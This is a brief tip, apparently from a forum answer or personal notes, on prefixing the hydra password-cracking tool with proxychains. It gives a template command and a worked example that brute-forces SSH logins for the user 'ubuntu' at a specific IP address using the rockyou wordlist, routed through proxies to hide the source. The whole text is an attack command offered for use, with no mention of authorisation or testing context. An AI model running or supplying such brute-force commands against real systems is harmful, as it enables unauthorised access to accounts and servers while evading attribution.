Just append `proxychains`.

```sh
proxychains hydra -l {username} -P {path_for_wordlist} ssh://{ip}
```
*`-l`: login*

For example:
```sh
proxychains hydra -l ubuntu -P /usr/share/wordlists/rockyou.txt.gz ssh://192.18.153.207
```
